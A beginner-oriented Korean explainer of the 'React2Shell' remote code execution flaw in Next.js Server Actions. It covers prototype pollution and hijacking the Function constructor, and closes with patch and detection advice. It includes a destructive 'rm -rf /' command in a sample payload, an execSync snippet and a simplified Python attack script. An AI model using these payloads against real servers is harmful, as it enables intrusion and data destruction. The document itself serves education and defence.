# React2Shell 취약점 - 초보자용 설명

## 1. 비유로 이해하기

### 택배 시스템으로 비유

```
일반 택배 (정상 요청):
┌─────────────────────────────────────────────────┐
│  보내는 사람: 고객                               │
│  받는 사람: 서버                                 │
│  내용물: "안녕하세요" (일반 데이터)              │
└─────────────────────────────────────────────────┘
         ↓
   서버가 열어봄 → "안녕하세요" 출력 → 끝

악성 택배 (공격 요청):
┌─────────────────────────────────────────────────┐
│  보내는 사람: 해커                               │
│  받는 사람: 서버                                 │
│  내용물: 폭탄처럼 생긴 물건                      │
│         (열면 자동으로 터지는 구조)              │
└─────────────────────────────────────────────────┘
         ↓
   서버가 열어봄 → 폭탄 터짐! → 해커 명령 실행됨
```

---

## 2. 단계별 설명

### Step 1: 특별한 문 두드리기

```
일반 요청:     "안녕하세요~" (정문으로 들어감)
공격 요청:     "Next-Action: x" 헤더 추가 (직원 전용문으로 들어감)
```

`Next-Action` 헤더 = **"나 직원이야, 특별 처리해줘"** 라고 속이는 것

Next.js는 이 헤더를 보면:
- "아, Server Action 요청이구나"
- "특별 처리 모드로 데이터를 파싱해야지"
- → **여기서 취약점 발생!**

---

### Step 2: 선물 포장 (데이터 형식)

```
Content-Type: multipart/form-data
```

이건 **택배 상자 형식**을 지정하는 것

```
┌──────────── 택배 상자 ────────────┐
│                                   │
│  [칸 0번] 악성 코드가 든 선물     │
│                                   │
│  [칸 1번] "0번 칸 열어봐" 메모    │
│                                   │
└───────────────────────────────────┘
```

---

### Step 3: 폭탄의 구조 (페이로드)

#### 단순화된 버전:
```json
{
  "then": "나를 Promise처럼 처리해줘",
  "_response": {
    "_prefix": "이 명령어 실행해: rm -rf / ",
    "_formData": {
      "get": "Function 생성자 줘"
    }
  }
}
```

#### 실제 동작:

**1) `"then"` 필드의 역할**
```
서버: "then이 있네? 이거 Promise인가?"
서버: "Promise처럼 처리해야지..."
서버: (함정에 빠짐)
```

**2) `__proto__` 트릭**
```javascript
// 정상적인 객체
{ name: "John" }

// 공격자의 객체
{
  name: "John",
  __proto__: { 악성코드 }  // ← 숨겨진 뒷문!
}
```

`__proto__`는 JavaScript에서 **모든 객체가 가진 숨겨진 연결고리**
→ 이걸 조작하면 원래 없던 기능을 추가할 수 있음

**3) `Function` 생성자 훔치기**
```javascript
// 정상적인 코드
function hello() { console.log("hi"); }

// Function 생성자로 동적 코드 실행
const 악성함수 = new Function("return process.mainModule.require('child_process').execSync('해커명령어')");
악성함수();  // ← 해커 명령어 실행됨!
```

---

## 3. 전체 흐름 (만화 버전)

```
[해커]                           [Next.js 서버]
  │                                    │
  │  "Next-Action: x" 헤더와           │
  │   악성 JSON 전송                   │
  │ ─────────────────────────────────▶ │
  │                                    │
  │                           "오, Server Action이네"
  │                           "데이터 파싱해볼까..."
  │                                    │
  │                           "then이 있네? Promise인가?"
  │                           "처리해보자..."
  │                                    │
  │                           "__proto__? 뭐지?"
  │                           (프로토타입 오염됨)
  │                                    │
  │                           "Function 생성자...?"
  │                           (함정에 빠짐)
  │                                    │
  │                           "execSync('해커명령어')"
  │                           (명령어 실행됨!!)
  │                                    │
  │  ◀───────────────────────────────  │
  │     "uid=1000(ubuntu)..."          │
  │     (서버 정보 유출)               │
[해커]                           [Next.js 서버]
  😈                                  💀
```

---

## 4. 왜 이게 가능한가?

### 핵심 문제: 검증 없는 역직렬화

```javascript
// 취약한 코드 (패치 전)
return moduleExports[metadata[NAME]];
// → 사용자 입력을 그대로 신뢰함!

// 안전한 코드 (패치 후)
if (hasOwnProperty.call(moduleExports, metadata[NAME])) {
  return moduleExports[metadata[NAME]];
}
// → "진짜 네 거 맞아?" 확인 후 처리
```

### 비유:
```
취약한 서버:
  손님: "저 VIP입니다"
  서버: "네~ 들어가세요" (확인 안 함)

안전한 서버:
  손님: "저 VIP입니다"
  서버: "신분증 보여주세요" (확인함)
```

---

## 5. 공격에 필요한 3가지

```
1. Next-Action 헤더     → 특별 처리 모드 활성화
2. multipart/form-data  → 악성 데이터를 담는 포장
3. 조작된 JSON          → 실제 폭탄 (프로토타입 오염 + RCE)
```

---

## 6. 실제 공격 코드 해석

```python
# 1. 헤더 설정
headers = {
    "Next-Action": "x",        # 아무 값이나 OK, 있기만 하면 됨
    "Content-Type": "multipart/form-data; boundary=..."
}

# 2. 악성 페이로드
payload = {
    "then": "$1:__proto__:then",           # "나를 Promise로 처리해"
    "_response": {
        "_prefix": "execSync('해커명령')",  # 실행할 명령어
        "_formData": {
            "get": "$1:constructor:constructor"  # Function 생성자 달라
        }
    }
}

# 3. 전송
requests.post(target, headers=headers, data=payload)
```

---

## 7. 방어 방법

### 개발자가 해야 할 것:
```bash
# Next.js 업데이트
npm update next@latest

# 또는 패치 패키지 설치
npx fix-react2shell-next
```

### 보안팀이 해야 할 것:
```
1. 취약 버전 사용 여부 스캔
2. WAF에서 Next-Action 헤더 + 의심스러운 페이로드 차단
3. 서버 로그에서 E{"digest" 응답 모니터링
```

---

## 8. 한 줄 요약

```
Next-Action 헤더로 특별 처리 모드 →
조작된 JSON으로 프로토타입 오염 →
Function 생성자 탈취 →
서버에서 해커 명령어 실행됨!
```

---

## 9. 관련 용어 정리

| 용어 | 쉬운 설명 |
|------|----------|
| **Server Action** | 서버에서 실행되는 특별한 함수 |
| **Flight Protocol** | React가 서버↔클라이언트 데이터 주고받는 방식 |
| **역직렬화** | 택배 상자 열기 (데이터 파싱) |
| **프로토타입 오염** | JavaScript 객체의 숨겨진 연결고리 조작 |
| **RCE** | Remote Code Execution, 원격 명령어 실행 |
| **execSync** | Node.js에서 시스템 명령어 실행하는 함수 |
